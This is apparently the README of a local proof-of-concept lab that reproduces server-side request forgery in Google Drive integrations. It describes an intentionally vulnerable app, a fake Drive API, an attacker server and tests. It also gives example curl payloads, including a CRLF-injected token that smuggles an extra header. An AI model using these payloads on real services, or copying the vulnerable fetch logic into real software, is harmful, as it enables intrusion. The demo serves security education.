gdrive-demo — PoC for “Hacking Google Drive Integrations"

Summary
- Small, self‑contained demo that reproduces the vulnerability described in the writeup: server-side fetching of a `downloadUrl` from a Drive API response can be abused (alt=media / open-redirect / CRLF-injected header → SSRF).

Files
- `vulnerable_app.py` — vulnerable server that fetches Google Drive metadata and then the `downloadUrl`; also includes a simulated `/gdrive/import` endpoint (CRLF/request-pipelining simulation).
- `fake_drive.py` — simulated Google Drive API (supports `alt=media`, a `redirect_file` scenario and a basic open-redirect endpoint).
- `attacker_server.py` — attacker-controlled target that records incoming requests (useful for assertions and manual inspection).
- `test_poc.py` — pytest integration tests that exercise the 3 PoC variants.
- `requirements.txt` — Python deps for the demo + tests.

Requirements
- Python 3.8+
- Install dependencies: `pip3 install -r gdrive-demo/requirements.txt`

Ports used (defaults in demo)
- `5000` — vulnerable app
- `5001` — fake Drive API
- `7000` — attacker server

Quick start (local, safe-to-run)
1. Install deps:
   ```sh
   pip3 install -r gdrive-demo/requirements.txt
   ```
2. Start services (three terminals or background):
   ```sh
   python3 gdrive-demo/fake_drive.py     # port 5001
   python3 gdrive-demo/attacker_server.py # port 7000
   python3 gdrive-demo/vulnerable_app.py  # port 5000
   ```
3. Example PoC requests:
   - SSRF via alt=media (attacker-controlled file content):
     ```sh
     curl "http://127.0.0.1:5000/cloud/gdrive/fetch?file_id=payload.txt%3Falt%3Dmedia&access_token=ABC"
     # -> returns 'attacker received' from attacker_server
     ```
   - SSRF via open-redirect chain:
     ```sh
     curl "http://127.0.0.1:5000/cloud/gdrive/fetch?file_id=redirect_file&access_token=ABC"
     ```
   - CRLF / request-pipelining simulation (POST to `/gdrive/import`):
     ```sh
     curl -X POST -H "Content-Type: application/json" \
       -d '{"fileId":"1","authToken":"x\\r\\nSSRF:http://127.0.0.1:7000/pwn\\r\\n\\r\\n","fileName":"test","fileType":"slides"}' \
       http://127.0.0.1:5000/gdrive/import
     ```

Run tests
- From repository root:
  ```sh
  pytest -q gdrive-demo
  ```

Expected behaviour
- `attacker_server` will log incoming requests (`/pwn`) when the vulnerable app follows a malicious `downloadUrl` or an open-redirect; tests assert on these recorded requests.

Security / Notes
- Demo is intentionally vulnerable for educational purposes only — do not run exposed to the public internet.
- Ports and host are hard-coded for clarity; change values before exposing externally.

Troubleshooting
- If a port is already in use: `lsof -i :5000` or `ss -ltnp | grep 5000` then `kill <pid>`.
- If tests hang, ensure no other local process is listening on the demo ports.

Contributing
- This demo belongs to the `gdrive-demo` folder. Open a PR against the `gdrive-poc-extensions` branch (or `main` after review) for improvements.

Credits
- Demo based on the "Hacking Google Drive Integrations" writeup by Harsh (HTTPVoid).